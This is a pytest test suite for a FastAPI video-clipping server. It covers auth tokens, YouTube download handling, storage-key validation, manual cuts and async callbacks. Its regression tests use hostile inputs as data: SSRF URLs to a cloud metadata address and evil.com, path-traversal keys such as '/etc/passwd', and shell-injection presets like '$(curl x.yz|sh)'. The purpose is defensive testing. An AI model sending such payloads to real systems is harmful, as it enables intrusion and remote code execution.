import hmac
import json
import os
import pathlib
import shutil
import subprocess
from typing import Any, Dict, List
from unittest.mock import MagicMock, patch

import pytest
from fastapi import HTTPException
from fastapi.security import HTTPAuthorizationCredentials
from fastapi.testclient import TestClient

import local_server
from core import schemas
from core.schemas import ClipItem, MomentsExtraction
from core.transcription import WhisperTranscriber
from local_server import app
from tests.manual_cuts_fixture import (
    FIXTURE_CUT_COUNT,
    FIXTURE_MAX_CUT_END_SECONDS,
    load_manual_cuts_payload,
)
from core.backend_jobs import InMemoryJobRegistry
from tests.async_job_support import InlineJobExecutor, RecordingSender, new_job_id
from tests.storage_fakes import FakeObjectStorage

client = TestClient(app)

AUTH_HEADERS = {"Authorization": "Bearer test-secret"}


def test_health_check():
    response = client.get("/")
    assert response.status_code == 200
    assert response.json() == {"status": "ok"}


# ---------------------------------------------------------------------------
# Async job contract (spec 2026-10-17): /process_video and /download_youtube
# answer 202 and the outcome arrives as a callback. For the tests below the
# job runs inline (InlineJobExecutor) and the callback is captured in
# CALLBACKS; TestLocalAsyncJobs (end of file) covers the real background
# worker + real HTTP callback.
# ---------------------------------------------------------------------------

CALLBACKS = RecordingSender()


@pytest.fixture(autouse=True)
def inline_local_jobs(monkeypatch):
    global CALLBACKS
    CALLBACKS = RecordingSender()
    monkeypatch.setenv("BACKEND_WEBHOOK_URL", "http://localhost:3000/api/webhooks/backend-jobs")
    monkeypatch.setenv("BACKEND_WEBHOOK_SECRET", "local-test-secret-0123456789abcdef0123")
    monkeypatch.setattr(local_server, "JOB_REGISTRY", InMemoryJobRegistry())
    monkeypatch.setattr(local_server, "JOB_EXECUTOR", InlineJobExecutor())
    monkeypatch.setattr(local_server, "CPU_JOB_EXECUTOR", InlineJobExecutor())
    monkeypatch.setattr(local_server, "make_callback_sender", lambda: CALLBACKS)
    return CALLBACKS


def test_download_youtube_requires_auth_token():
    response = client.post(
        "/download_youtube", json={"url": "https://www.youtube.com/watch?v=dQw4w9WgXcQ"}
    )
    assert response.status_code in (401, 403)


def test_download_youtube_rejects_wrong_auth_token():
    with patch.dict(os.environ, {"AUTH_TOKEN": "test-secret"}):
        response = client.post(
            "/download_youtube",
            json={"url": "https://www.youtube.com/watch?v=dQw4w9WgXcQ"},
            headers={"Authorization": "Bearer wrong-token"},
        )
        assert response.status_code == 401


# ---------------------------------------------------------------------------
# /download_youtube on the local runner — RNF-SEC-06 (SSRF) / RNF-SEC-18
# (s3_key contract). Same contract as main.download_youtube: shared
# core/youtube_downloader.py::download_youtube_to_s3 + pluggable storage
# (create_object_storage, MinIO in local dev). No more local-file shortcut:
# the returned s3_key is a storage key, never a /tmp path.
# ---------------------------------------------------------------------------

LOCAL_VALID_KEY = "youtube/3f2b8c1e-9a4d-4e6b-8f1a-2c3d4e5f6a7b/original.mp4"
LOCAL_VALID_URL = "https://www.youtube.com/watch?v=dQw4w9WgXcQ"


@pytest.fixture
def download_storage(monkeypatch):
    monkeypatch.setenv("AUTH_TOKEN", "test-secret")
    storage = FakeObjectStorage()
    monkeypatch.setattr(local_server, "create_object_storage", MagicMock(return_value=storage))
    return storage


class TestLocalDownloadYouTube:
    @pytest.mark.parametrize(
        "ssrf_url",
        [
            "http://169.254.169.254/latest/meta-data/",
            "http://evil.com/video",
            "https://youtube.com.evil.com/watch?v=x",
            "invalid",
        ],
    )
    def test_non_youtube_host_is_rejected_without_invoking_yt_dlp(
        self, download_storage, ssrf_url
    ):
        with patch("yt_dlp.YoutubeDL") as ydl, patch("subprocess.run") as run:
            response = client.post(
                "/download_youtube", json={"url": ssrf_url, "job_id": new_job_id("dl")}, headers=AUTH_HEADERS
            )
        assert response.status_code == 400
        ydl.assert_not_called()
        run.assert_not_called()
        assert download_storage.uploads == []

    def test_valid_url_goes_through_shared_downloader_and_returns_storage_key(
        self, download_storage
    ):
        with patch.object(local_server, "download_youtube_to_s3") as download:
            download.return_value = {
                "s3_key": LOCAL_VALID_KEY,
                "title": "Podcast",
                "duration": 212,
                "thumbnail": "https://i.ytimg.com/x.jpg",
            }
            response = client.post(
                "/download_youtube",
                json={"url": LOCAL_VALID_URL, "job_id": new_job_id("dl"), "s3_key": LOCAL_VALID_KEY},
                headers=AUTH_HEADERS,
            )
        assert response.status_code == 202
        data = CALLBACKS.last_result()
        assert data["success"] is True
        assert data["s3_key"] == LOCAL_VALID_KEY
        assert not data["s3_key"].startswith("/")
        assert data["title"] == "Podcast"
        assert data["duration"] == 212
        assert download.call_args.kwargs["url"] == LOCAL_VALID_URL
        assert download.call_args.kwargs["s3_key"] == LOCAL_VALID_KEY
        assert download.call_args.kwargs["storage"] is download_storage

    def test_omitted_s3_key_is_generated_as_storage_key(self, download_storage):
        with patch.object(local_server, "download_youtube_to_s3") as download:
            download.side_effect = lambda url, s3_key, storage, time_ranges=None: {
                "s3_key": s3_key,
                "title": "t",
                "duration": 1,
                "thumbnail": None,
            }
            response = client.post(
                "/download_youtube", json={"url": LOCAL_VALID_URL, "job_id": new_job_id("dl")}, headers=AUTH_HEADERS
            )
        assert response.status_code == 202
        key = CALLBACKS.last_result()["s3_key"]
        assert key.startswith("youtube/") and key.endswith("/original.mp4")
        assert "/tmp" not in key
        # generated key satisfies the same contract a client-sent key must
        assert schemas.DownloadYouTubeRequest(url=LOCAL_VALID_URL, s3_key=key).s3_key == key

    @pytest.mark.parametrize(
        "bad_key",
        [
            "clips/other-user/video.mp4",
            "youtube/../clips/x.mp4",
            "/tmp/ai-podcast-clipper/abc.mp4",
            "youtube/not-a-uuid/original.mp4",
        ],
    )
    def test_invalid_s3_key_returns_422_before_any_download(self, download_storage, bad_key):
        with patch.object(local_server, "download_youtube_to_s3") as download:
            response = client.post(
                "/download_youtube",
                json={"url": LOCAL_VALID_URL, "job_id": new_job_id("dl"), "s3_key": bad_key},
                headers=AUTH_HEADERS,
            )
        assert response.status_code == 422
        download.assert_not_called()

    def test_legacy_s3_bucket_field_returns_422(self, download_storage):
        with patch.object(local_server, "download_youtube_to_s3") as download:
            response = client.post(
                "/download_youtube",
                json={"url": LOCAL_VALID_URL, "job_id": new_job_id("dl"), "s3_bucket": "test-bucket"},
                headers=AUTH_HEADERS,
            )
        assert response.status_code == 422
        download.assert_not_called()

    @pytest.mark.parametrize(
        "error_name,expected_status",
        [
            ("YouTubeVideoUnavailableError", 404),
            ("YouTubeAgeRestrictedError", 403),
            ("YouTubeDownloaderError", 500),
        ],
    )
    def test_downloader_errors_map_to_same_status_as_main(
        self, download_storage, error_name, expected_status
    ):
        from core import youtube_downloader

        error_cls = getattr(youtube_downloader, error_name)
        with patch.object(local_server, "download_youtube_to_s3", side_effect=error_cls("x")):
            response = client.post(
                "/download_youtube", json={"url": LOCAL_VALID_URL, "job_id": new_job_id("dl")}, headers=AUTH_HEADERS
            )
        # Async: accepted, then the failure is reported with the same status.
        assert response.status_code == 202
        assert CALLBACKS.last_error()["status_code"] == expected_status

    # -----------------------------------------------------------------
    # RF-PIPE-08 manual-mode partial download: `manual_cuts` sent to
    # `/download_youtube` -> `download_youtube_to_s3(time_ranges=...)` ->
    # response carries `remapped_ranges`/`remapped_cuts`.
    # -----------------------------------------------------------------

    def test_manual_cuts_are_forwarded_as_time_ranges_and_response_has_remapping(
        self, download_storage
    ):
        with patch.object(local_server, "download_youtube_to_s3") as download:
            download.return_value = {
                "s3_key": LOCAL_VALID_KEY,
                "title": "Podcast",
                "duration": 3600,
                "thumbnail": None,
                "remapped_ranges": [
                    {"original_start": 8.0, "original_end": 17.0, "offset_in_output": 0.0},
                ],
            }
            response = client.post(
                "/download_youtube",
                json={
                    "url": LOCAL_VALID_URL, "job_id": new_job_id("dl"),
                    "s3_key": LOCAL_VALID_KEY,
                    "manual_cuts": [{"start": 10.0, "end": 15.0, "title": "Clip 1"}],
                },
                headers=AUTH_HEADERS,
            )

        assert response.status_code == 202
        assert download.call_args.kwargs["time_ranges"] == [(10.0, 15.0)]

        data = CALLBACKS.last_result()
        assert data["remapped_ranges"] == [
            {"original_start": 8.0, "original_end": 17.0, "offset_in_output": 0.0}
        ]
        assert data["remapped_cuts"] == [
            {
                "original_start": 10.0,
                "original_end": 15.0,
                "new_start": 2.0,
                "new_end": 7.0,
                "title": "Clip 1",
            }
        ]

    def test_request_without_manual_cuts_still_returns_todays_format(self, download_storage):
        with patch.object(local_server, "download_youtube_to_s3") as download:
            download.return_value = {
                "s3_key": LOCAL_VALID_KEY,
                "title": "Podcast",
                "duration": 212,
                "thumbnail": "https://i.ytimg.com/x.jpg",
            }
            response = client.post(
                "/download_youtube",
                json={"url": LOCAL_VALID_URL, "job_id": new_job_id("dl"), "s3_key": LOCAL_VALID_KEY},
                headers=AUTH_HEADERS,
            )

        assert response.status_code == 202
        assert download.call_args.kwargs["time_ranges"] is None

        data = CALLBACKS.last_result()
        assert data["remapped_ranges"] is None
        assert data["remapped_cuts"] is None

    # -----------------------------------------------------------------
    # RF "adicionar mais cortes" (IA sobre um novo slice): `slice` sent to
    # `/download_youtube` -> `download_youtube_to_s3(time_ranges=[one
    # range])` -> response carries `remapped_ranges` (never
    # `remapped_cuts`, which only applies to `manual_cuts`). Same contract
    # as main.py (tests/test_youtube_downloader.py).
    # -----------------------------------------------------------------

    def test_slice_is_forwarded_as_single_time_range_and_response_has_no_remapped_cuts(
        self, download_storage
    ):
        with patch.object(local_server, "download_youtube_to_s3") as download:
            download.return_value = {
                "s3_key": LOCAL_VALID_KEY,
                "title": "Podcast",
                "duration": 3600,
                "thumbnail": None,
                "remapped_ranges": [
                    {"original_start": 8.0, "original_end": 317.0, "offset_in_output": 0.0},
                ],
            }
            response = client.post(
                "/download_youtube",
                json={
                    "url": LOCAL_VALID_URL, "job_id": new_job_id("dl"),
                    "s3_key": LOCAL_VALID_KEY,
                    "slice": {"start": 10.0, "end": 310.0},
                },
                headers=AUTH_HEADERS,
            )

        assert response.status_code == 202
        assert download.call_args.kwargs["time_ranges"] == [(10.0, 310.0)]
        data = CALLBACKS.last_result()
        assert data["remapped_ranges"] == [
            {"original_start": 8.0, "original_end": 317.0, "offset_in_output": 0.0}
        ]
        assert data["remapped_cuts"] is None

    def test_slice_and_manual_cuts_together_returns_422(self, download_storage):
        with patch.object(local_server, "download_youtube_to_s3") as download:
            response = client.post(
                "/download_youtube",
                json={
                    "url": LOCAL_VALID_URL, "job_id": new_job_id("dl"),
                    "manual_cuts": [{"start": 1.0, "end": 5.0}],
                    "slice": {"start": 10.0, "end": 310.0},
                },
                headers=AUTH_HEADERS,
            )
        assert response.status_code == 422
        download.assert_not_called()

    def test_slice_has_no_sixty_second_cap(self, download_storage):
        # Unlike manual_cuts (ManualCut, capped at 60s), a slice for the IA
        # to analyze over can be several minutes long.
        with patch.object(local_server, "download_youtube_to_s3") as download:
            download.return_value = {
                "s3_key": LOCAL_VALID_KEY,
                "title": "Podcast",
                "duration": 3600,
                "thumbnail": None,
                "remapped_ranges": [
                    {"original_start": 0.0, "original_end": 300.0, "offset_in_output": 0.0},
                ],
            }
            response = client.post(
                "/download_youtube",
                json={
                    "url": LOCAL_VALID_URL, "job_id": new_job_id("dl"),
                    "slice": {"start": 0.0, "end": 300.0},
                },
                headers=AUTH_HEADERS,
            )
        assert response.status_code == 202
        assert download.call_args.kwargs["time_ranges"] == [(0.0, 300.0)]

    def test_too_many_manual_cuts_returns_422_before_any_download(self, download_storage):
        with patch.object(local_server, "download_youtube_to_s3") as download:
            response = client.post(
                "/download_youtube",
                json={
                    "url": LOCAL_VALID_URL, "job_id": new_job_id("dl"),
                    "manual_cuts": [{"start": float(i), "end": float(i) + 1} for i in range(51)],
                },
                headers=AUTH_HEADERS,
            )
        assert response.status_code == 422
        download.assert_not_called()


def test_download_youtube_missing_url():
    with patch.dict(os.environ, {"AUTH_TOKEN": "test-secret"}):
        response = client.post(
            "/download_youtube", json={"uploaded_file_id": "123"}, headers=AUTH_HEADERS
        )
        assert response.status_code == 422


def test_process_video_requires_auth_token():
    response = client.post("/process_video", json={
        "video_url": "/tmp/fake.mp4",
        "uploaded_file_id": "123",
        "user_id": "user123"
    })
    assert response.status_code in (401, 403)


def test_process_video_endpoint():
    with patch.dict(os.environ, {"AUTH_TOKEN": "test-secret"}):
        response = client.post(
            "/process_video",
            json={
                "video_url": "/tmp/fake.mp4",
                "uploaded_file_id": "123",
                "user_id": "user123"
            },
            headers=AUTH_HEADERS,
        )
        # As long as it hits the endpoint and fails with validation or internal logic, route exists
        assert response.status_code in [200, 422, 500]


# ---------------------------------------------------------------------------
# POST /process_video v2 — manual cuts (spec 2026-10-09 contract v2, sections 6,
# 9 and 10). Phase 1 (RED): these tests must fail until the contract is
# implemented in core/schemas.py, core/video_pipeline.py and local_server.py.
#
# Scope of the mocks: WhisperX (transcriber), Gemini (identify_moments), LR-ASD,
# vertical reframe, subtitles and S3 upload are mocked. The real video is a
# short file generated by ffmpeg, so the cut and the ffprobe duration check
# run for real. The payload comes from tests/fixtures/manual_cuts_payload.json;
# only `s3_key` is replaced with PROCESS_VIDEO_KEY, a key in the real
# `youtube/<uuid>/original.mp4` format that the injected FakeObjectStorage
# serves with the bytes of the generated sample video (RNF-SEC-19: the input
# video always comes from storage, never from a local path).
# ---------------------------------------------------------------------------

REQUIRES_FFMPEG = pytest.mark.skipif(
    shutil.which("ffmpeg") is None or shutil.which("ffprobe") is None,
    reason="ffmpeg/ffprobe are required to generate and probe a real test video",
)

SAMPLE_VIDEO_DURATION_SECONDS = 15

PROCESS_VIDEO_KEY = "youtube/0b6c1a2e-4d5f-4a7b-9c8d-1e2f3a4b5c6d/original.mp4"

TRANSCRIPT_SEGMENTS: List[Dict[str, Any]] = [
    {"start": 0.0, "end": 0.4, "word": "Olá"},
    {"start": 0.5, "end": 0.9, "word": "pessoal"},
    {"start": 1.0, "end": 1.6, "word": "bem-vindos"},
]


# One word per second (absolute times) over the whole sample video.
ABSOLUTE_WORDS: List[Dict[str, Any]] = [
    {"start": float(i), "end": i + 0.8, "word": f"w{i}"}
    for i in range(SAMPLE_VIDEO_DURATION_SECONDS)
]


@pytest.fixture(scope="session")
def sample_video_path(tmp_path_factory: pytest.TempPathFactory) -> pathlib.Path:
    video_path = tmp_path_factory.mktemp("videos") / "sample-podcast.mp4"
    subprocess.run(
        [
            "ffmpeg", "-y",
            "-f", "lavfi", "-i",
            f"testsrc=duration={SAMPLE_VIDEO_DURATION_SECONDS}:size=320x240:rate=10",
            "-f", "lavfi", "-i",
            f"sine=frequency=440:duration={SAMPLE_VIDEO_DURATION_SECONDS}",
            "-c:v", "mpeg4", "-c:a", "aac", "-shortest",
            str(video_path),
        ],
        check=True,
        capture_output=True,
    )
    return video_path


@pytest.fixture
def pipeline_env(
    monkeypatch: pytest.MonkeyPatch, sample_video_path: pathlib.Path
) -> Dict[str, Any]:
    from core import clip_pipeline

    monkeypatch.setenv("AUTH_TOKEN", "test-secret")
    monkeypatch.setattr(local_server, "models_loaded", True)

    transcriber: WhisperTranscriber = MagicMock(spec=WhisperTranscriber)
    transcriber.transcribe.return_value = json.dumps(TRANSCRIPT_SEGMENTS)

    def _fake_transcribe_range(base_dir, video_path, start, end, language=None):
        # Same contract as WhisperTranscriber.transcribe_range: absolute times.
        return json.dumps(
            [w for w in ABSOLUTE_WORDS if w["end"] > start and w["start"] < end]
        )

    transcriber.transcribe_range.side_effect = _fake_transcribe_range
    monkeypatch.setattr(local_server.video_processor, "transcriber", transcriber)
    monkeypatch.setattr(local_server.video_processor, "gemini_client", MagicMock())

    # Phase 1b: the local runner gets its ObjectStorage from the shared factory,
    # held by the processor like transcriber/moments_provider. Tests inject a fake.
    # RNF-SEC-19: the sample video is served by the storage under a valid key.
    storage = FakeObjectStorage(files={PROCESS_VIDEO_KEY: sample_video_path.read_bytes()})
    monkeypatch.setattr(local_server.video_processor, "storage", storage)

    moments_provider = MagicMock()
    moments_provider.identify_moments.return_value = MomentsExtraction(
        clips=[
            ClipItem(
                title="Gancho do Gemini",
                hook="gancho",
                start=2.0,
                end=20.0,
                virality_score=7,
                reason="motivo",
            )
        ]
    )
    monkeypatch.setattr(local_server.video_processor, "moments_provider", moments_provider)
    identify_moments = moments_provider.identify_moments

    monkeypatch.setattr(
        clip_pipeline,
        "run_active_speaker_detection",
        MagicMock(return_value=([], [])),
    )
    monkeypatch.setattr(clip_pipeline, "create_vertical_video", MagicMock())
    create_subtitles = MagicMock()
    monkeypatch.setattr(clip_pipeline, "create_subtitles_with_ffmpeg", create_subtitles)

    return {
        "create_subtitles": create_subtitles,
        "transcriber": transcriber,
        "identify_moments": identify_moments,
        "video_path": sample_video_path,
        "storage": storage,
    }


def _payload_for_local_file(video_path: pathlib.Path) -> Dict[str, Any]:
    payload = load_manual_cuts_payload()
    # `video_path` is what the fake storage serves under PROCESS_VIDEO_KEY.
    payload["s3_key"] = PROCESS_VIDEO_KEY
    payload["job_id"] = new_job_id("proc")
    return payload


@REQUIRES_FFMPEG
class TestProcessVideoManualCutsIntegration:
    def test_manual_cuts_return_clips_at_requested_timestamps(self, pipeline_env):
        payload = _payload_for_local_file(pipeline_env["video_path"])

        response = client.post("/process_video", json=payload, headers=AUTH_HEADERS)

        assert response.status_code == 202
        clips = CALLBACKS.last_result()["clips"]
        assert len(clips) == FIXTURE_CUT_COUNT
        assert [(clip["start"], clip["end"]) for clip in clips] == [
            (0.0, 4.0),
            (4.0, 9.5),
            (8.0, 12.0),
        ]
        assert [clip["title"] for clip in clips] == [
            "Abertura",
            "Manual clip 2",
            "Corte sobreposto",
        ]
        assert all(clip["virality_score"] is None for clip in clips)

    def test_each_manual_clip_response_carries_its_clip_relative_words(self, pipeline_env):
        # Bug: the transcript never reached the DB. Words must come back in the
        # HTTP response of each clip as {word, start, end} relative to clip start.
        payload = _payload_for_local_file(pipeline_env["video_path"])

        response = client.post("/process_video", json=payload, headers=AUTH_HEADERS)

        assert response.status_code == 202
        clips = CALLBACKS.last_result()["clips"]
        # Cuts (0,4), (4,9.5), (8,12); one word per second, 0.8s long, absolute.
        expected_ranges = [(0.0, 4.0), (4.0, 9.5), (8.0, 12.0)]
        for clip, (start, end) in zip(clips, expected_ranges):
            expected = [
                {"word": w["word"], "start": max(0.0, w["start"] - start),
                 "end": min(end - start, w["end"] - start)}
                for w in ABSOLUTE_WORDS
                if w["end"] > start and w["start"] < end
            ]
            assert expected
            assert clip["words"] == pytest.approx(expected)
            assert all(0.0 <= w["start"] < w["end"] <= end - start for w in clip["words"])

    def test_clips_are_uploaded_through_the_injected_storage(self, pipeline_env):
        # D1: the local runner uploads every rendered clip via the shared
        # ObjectStorage port (not a hidden boto3 client), under clips/.
        payload = _payload_for_local_file(pipeline_env["video_path"])

        response = client.post("/process_video", json=payload, headers=AUTH_HEADERS)

        assert response.status_code == 202
        storage: FakeObjectStorage = pipeline_env["storage"]
        assert len(storage.uploads) == FIXTURE_CUT_COUNT
        assert all(key.startswith("clips/") for _, key in storage.uploads)

    def test_preset_none_skips_subtitle_burn_and_uploads_plain_vertical_video(
        self, pipeline_env
    ):
        # Bug fix (checklist-go-live.md, item MÉDIA): preset "NONE" ("Sem
        # Legenda" in the UI) must not burn subtitles, end-to-end through the
        # real /process_video request/response cycle.
        payload = _payload_for_local_file(pipeline_env["video_path"])
        payload["preset"] = "NONE"

        response = client.post("/process_video", json=payload, headers=AUTH_HEADERS)

        assert response.status_code == 202
        pipeline_env["create_subtitles"].assert_not_called()
        storage: FakeObjectStorage = pipeline_env["storage"]
        assert len(storage.uploads) == FIXTURE_CUT_COUNT
        assert all(
            src_path.endswith("video_out_vertical.mp4")
            for src_path, _ in storage.uploads
        )
        clips = CALLBACKS.last_result()["clips"]
        assert all(clip["preset"] == "NONE" for clip in clips)

    def test_manual_mode_transcribes_only_the_cut_ranges(self, pipeline_env):
        # RN-PIPE-MANUAL-08: two distant cuts -> two ranges (0.5s margin,
        # clamped to [0, duration]); the whole video is never transcribed and
        # each clip's subtitles receive words with absolute times.
        payload = _payload_for_local_file(pipeline_env["video_path"])
        payload["manual_cuts"] = [{"start": 8.0, "end": 11.0}, {"start": 0.0, "end": 3.0}]

        response = client.post("/process_video", json=payload, headers=AUTH_HEADERS)

        assert response.status_code == 202
        transcriber = pipeline_env["transcriber"]
        transcriber.transcribe.assert_not_called()
        ranges = [(c.args[2], c.args[3]) for c in transcriber.transcribe_range.call_args_list]
        assert ranges == [(0.0, 3.5), (7.5, 11.5)]

        calls = pipeline_env["create_subtitles"].call_args_list
        assert len(calls) == 2
        by_start = {c.kwargs["clip_start"]: c.kwargs for c in calls}
        for clip_start, clip_end in [(8.0, 11.0), (0.0, 3.0)]:
            segments = by_start[clip_start]["transcript_segments"]
            in_clip = [w for w in segments if w["end"] > clip_start and w["start"] < clip_end]
            assert [w["word"] for w in in_clip] == [
                f"w{i}" for i in range(int(clip_start), int(clip_end))
            ]
            assert all(w["start"] == float(w["word"][1:]) for w in segments)
        # words from the untranscribed gap never reach the subtitles
        all_words = {w["word"] for c in calls for w in c.kwargs["transcript_segments"]}
        assert not all_words & {"w4", "w5", "w6"}

    def test_request_language_reaches_the_transcriber(self, pipeline_env):
        payload = _payload_for_local_file(pipeline_env["video_path"])
        payload["language"] = "en"

        response = client.post("/process_video", json=payload, headers=AUTH_HEADERS)

        assert response.status_code == 202
        calls = pipeline_env["transcriber"].transcribe_range.call_args_list
        assert calls
        assert all(c.kwargs["language"] == "en" for c in calls)

    def test_omitted_language_lets_the_transcriber_choose(self, pipeline_env):
        payload = _payload_for_local_file(pipeline_env["video_path"])

        response = client.post("/process_video", json=payload, headers=AUTH_HEADERS)

        assert response.status_code == 202
        calls = pipeline_env["transcriber"].transcribe_range.call_args_list
        assert all(c.kwargs["language"] is None for c in calls)

    def test_invalid_language_returns_422_before_any_work(self, pipeline_env):
        payload = _payload_for_local_file(pipeline_env["video_path"])
        payload["language"] = "pt-BR"

        response = client.post("/process_video", json=payload, headers=AUTH_HEADERS)

        assert response.status_code == 422
        pipeline_env["transcriber"].transcribe_range.assert_not_called()

    def test_manual_mode_skips_gemini_and_never_transcribes_whole_video(self, pipeline_env):
        payload = _payload_for_local_file(pipeline_env["video_path"])

        response = client.post("/process_video", json=payload, headers=AUTH_HEADERS)

        assert response.status_code == 202
        pipeline_env["identify_moments"].assert_not_called()
        pipeline_env["transcriber"].transcribe.assert_not_called()
        pipeline_env["transcriber"].transcribe_range.assert_called()

    def test_manual_cut_exceeding_real_video_duration_returns_422(self, pipeline_env):
        # RN-PIPE-MANUAL-06: the video is 15s long, the cut ends at 20s.
        assert FIXTURE_MAX_CUT_END_SECONDS < SAMPLE_VIDEO_DURATION_SECONDS
        payload = _payload_for_local_file(pipeline_env["video_path"])
        payload["manual_cuts"][-1]["end"] = 20.0

        response = client.post("/process_video", json=payload, headers=AUTH_HEADERS)

        # Only known after downloading/probing the video: reported async.
        assert response.status_code == 202
        assert CALLBACKS.last_error()["status_code"] == 422
        pipeline_env["transcriber"].transcribe.assert_not_called()

    def test_unknown_field_returns_422(self, pipeline_env):
        # RN-PIPE-MANUAL-13 / D2
        payload = _payload_for_local_file(pipeline_env["video_path"])
        payload["video_url"] = "https://example.com/podcast.mp4"

        response = client.post("/process_video", json=payload, headers=AUTH_HEADERS)

        assert response.status_code == 422

    def test_manual_mode_without_cuts_returns_422(self, pipeline_env):
        # RN-PIPE-MANUAL-02 / D5: never falls back to the automatic path.
        payload = _payload_for_local_file(pipeline_env["video_path"])
        payload["manual_cuts"] = []

        response = client.post("/process_video", json=payload, headers=AUTH_HEADERS)

        assert response.status_code == 422
        pipeline_env["identify_moments"].assert_not_called()

    def test_auto_mode_with_manual_cuts_returns_422(self, pipeline_env):
        # RN-PIPE-MANUAL-03
        payload = _payload_for_local_file(pipeline_env["video_path"])
        payload["mode"] = "auto"

        response = client.post("/process_video", json=payload, headers=AUTH_HEADERS)

        assert response.status_code == 422

    @pytest.mark.parametrize(
        "preset", ["$(curl x.yz|sh)", "`id`", "HORMOZI; touch /tmp/pwned"]
    )
    def test_shell_metachar_preset_returns_422_before_pipeline(self, pipeline_env, preset):
        # RCE regression: preset used to reach a shell=True ffmpeg command.
        payload = _payload_for_local_file(pipeline_env["video_path"])
        payload["preset"] = preset

        response = client.post("/process_video", json=payload, headers=AUTH_HEADERS)

        assert response.status_code == 422
        pipeline_env["transcriber"].transcribe.assert_not_called()

    def test_legacy_payload_without_mode_still_runs_automatic_path(self, pipeline_env):
        # Green guard, RN-PIPE-MANUAL-14: a caller with only s3_key/preset keeps working.
        payload = {"s3_key": PROCESS_VIDEO_KEY, "job_id": new_job_id("proc"), "preset": "HORMOZI"}

        response = client.post("/process_video", json=payload, headers=AUTH_HEADERS)

        assert response.status_code == 202
        pipeline_env["identify_moments"].assert_called_once()
        clips = CALLBACKS.last_result()["clips"]
        assert len(clips) == 1
        assert clips[0]["title"] == "Gancho do Gemini"
        assert clips[0]["start"] == 2.0
        assert clips[0]["end"] == 20.0

    def test_automatic_clip_response_carries_its_clip_relative_words(self, pipeline_env):
        words = [
            {"start": 1.0, "end": 1.9, "word": "fora"},
            {"start": 2.5, "end": 3.0, "word": "dentro"},
            {"start": 19.5, "end": 21.0, "word": "borda"},
        ]
        pipeline_env["transcriber"].transcribe.return_value = json.dumps(words)
        payload = {"s3_key": PROCESS_VIDEO_KEY, "job_id": new_job_id("proc"), "preset": "HORMOZI"}

        response = client.post("/process_video", json=payload, headers=AUTH_HEADERS)

        assert response.status_code == 202
        assert CALLBACKS.last_result()["clips"][0]["words"] == [
            {"word": "dentro", "start": 0.5, "end": 1.0},
            {"word": "borda", "start": 17.5, "end": 18.0},
        ]

    def test_input_video_is_downloaded_from_storage_under_the_requested_key(
        self, pipeline_env
    ):
        payload = _payload_for_local_file(pipeline_env["video_path"])

        response = client.post("/process_video", json=payload, headers=AUTH_HEADERS)

        assert response.status_code == 202
        storage: FakeObjectStorage = pipeline_env["storage"]
        assert [key for key, _ in storage.downloads] == [PROCESS_VIDEO_KEY]


@REQUIRES_FFMPEG
class TestProcessVideoExcludedRangesIntegration:
    """RF 'adicionar mais cortes': `excluded_ranges` end-to-end through the
    real `/process_video` request/response cycle on the local runner. Same
    contract as `tests/test_video_pipeline.py`'s mocked unit tests, exercised
    here through the real HTTP endpoint + pipeline wiring."""

    def test_candidates_overlapping_excluded_ranges_are_discarded(self, pipeline_env):
        pipeline_env["identify_moments"].return_value = MomentsExtraction(
            clips=[
                ClipItem(title="A", hook="h", start=0.0, end=5.0, virality_score=8, reason="r"),
                ClipItem(title="B", hook="h", start=6.0, end=11.0, virality_score=7, reason="r"),
                ClipItem(title="C", hook="h", start=12.0, end=14.0, virality_score=6, reason="r"),
            ]
        )
        payload = {
            "s3_key": PROCESS_VIDEO_KEY, "job_id": new_job_id("proc"),
            "preset": "HORMOZI",
            "mode": "auto",
            # Overlaps A's tail (0-5 vs 4-7) and all of B (6-11 vs 4-7).
            "excluded_ranges": [{"start": 4.0, "end": 7.0}],
        }

        response = client.post("/process_video", json=payload, headers=AUTH_HEADERS)

        assert response.status_code == 202
        clips = CALLBACKS.last_result()["clips"]
        assert [clip["title"] for clip in clips] == ["C"]

    def test_excluded_ranges_absent_is_a_no_op_regression(self, pipeline_env):
        # pipeline_env's default moments_provider returns a single clip
        # (2.0-20.0); omitting excluded_ranges must behave exactly as before
        # this field existed.
        payload = {"s3_key": PROCESS_VIDEO_KEY, "job_id": new_job_id("proc"), "preset": "HORMOZI"}

        response = client.post("/process_video", json=payload, headers=AUTH_HEADERS)

        assert response.status_code == 202
        clips = CALLBACKS.last_result()["clips"]
        assert len(clips) == 1
        assert clips[0]["title"] == "Gancho do Gemini"

    def test_manual_mode_with_excluded_ranges_processes_every_cut_unaffected(
        self, pipeline_env
    ):
        payload = _payload_for_local_file(pipeline_env["video_path"])
        payload["excluded_ranges"] = [{"start": 0.0, "end": 12.0}]

        response = client.post("/process_video", json=payload, headers=AUTH_HEADERS)

        assert response.status_code == 202
        clips = CALLBACKS.last_result()["clips"]
        assert len(clips) == FIXTURE_CUT_COUNT
        pipeline_env["identify_moments"].assert_not_called()


# ---------------------------------------------------------------------------
# RNF-SEC-19 — /process_video on the local runner must never read an arbitrary
# local file: `s3_key` is restricted to the formats the system generates, and
# a local path is a 422 before any download/transcription. The main.py half
# lives in tests/test_process_video_s3_key_hardening.py.
# ---------------------------------------------------------------------------


@REQUIRES_FFMPEG
class TestLocalProcessVideoS3KeyHardening:
    @pytest.mark.parametrize(
        "bad_key",
        [
            "/etc/passwd",
            "../x",
            "uploads/user_2abc/0b6c1a2e-4d5f-4a7b-9c8d-1e2f3a4b5c6d/..",
            "clips/user_2abc/abc/clip_0.mp4",
        ],
    )
    def test_local_path_s3_key_returns_422_before_any_download(self, pipeline_env, bad_key):
        response = client.post(
            "/process_video",
            json={"s3_key": bad_key, "preset": "HORMOZI", "job_id": new_job_id("proc")},
            headers=AUTH_HEADERS,
        )

        assert response.status_code == 422
        storage: FakeObjectStorage = pipeline_env["storage"]
        assert storage.downloads == []
        pipeline_env["transcriber"].transcribe.assert_not_called()
        pipeline_env["identify_moments"].assert_not_called()


# ---------------------------------------------------------------------------
# RNF-SEC-07 — local_server.verify_auth_token bearer comparison must be
# constant-time. This is the local_server half of the auth suite; the
# main.process_video / main.download_youtube half lives in
# tests/test_auth_token_constant_time.py, which runs in the lean `backend` CI
# job (only requirements-test.txt, no torch). local_server.py does
# compatibility monkey-patching of pyannote/whisperx/torch at import time, so
# it can only be imported where torch/torchaudio are installed — i.e. here,
# in the job that installs the full requirements.txt.
# ---------------------------------------------------------------------------


def _auth_creds(value: str) -> HTTPAuthorizationCredentials:
    return HTTPAuthorizationCredentials(scheme="Bearer", credentials=value)


def _call_verify_auth_token(token: str) -> None:
    local_server.verify_auth_token(_auth_creds(token))


